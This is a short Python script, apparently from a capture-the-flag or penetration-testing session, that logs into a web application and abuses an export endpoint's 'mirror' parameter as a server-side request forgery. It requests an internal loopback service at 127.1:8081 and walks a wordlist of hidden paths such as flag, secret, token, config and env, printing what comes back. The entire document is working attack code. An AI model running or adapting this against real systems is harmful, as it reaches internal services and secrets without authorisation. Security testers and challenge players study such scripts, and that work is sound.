from h import S, txt
import json, itertools
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def ssrf(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    d=txt(bd)
    try:
        j=json.loads(d)
        m=j.get("mirror_result",{})
        return m
    except Exception:
        return {"raw": d[:200]}
words = """render renderer render_url renderer_url screenshot shot page pdf html to_image image url2png
api/api api/v1 api/v2 api/render api/renderer api/screenshot api/page api/pdf api/html api/shot
internal/internal/render internal/health internal/flag health healthz alive ready status ping metrics
admin login console debug _debug __debug__ test dev source code app main index home default
check url checker safe validate verify scan probe fetch grab get curl proxy mirror sync export order bill
flag flags config env envs secret secrets key keys token tokens file read lfi load open stream
browser chromium chrome puppeteer selenium playwright wkhtml wkhtmltopdf print tofile download
""".split()
seen={}
for w in words:
    for path in ["/"+w]:
        m=ssrf("http://127.1:8081"+path)
        st=m.get("status"); b=m.get("body",""); e=m.get("error","")
        sig = (st, (b[:60] if b else e[:40]))
        print(path.ljust(28), st, (b[:80].replace("\n"," ") if b else e[:70]))
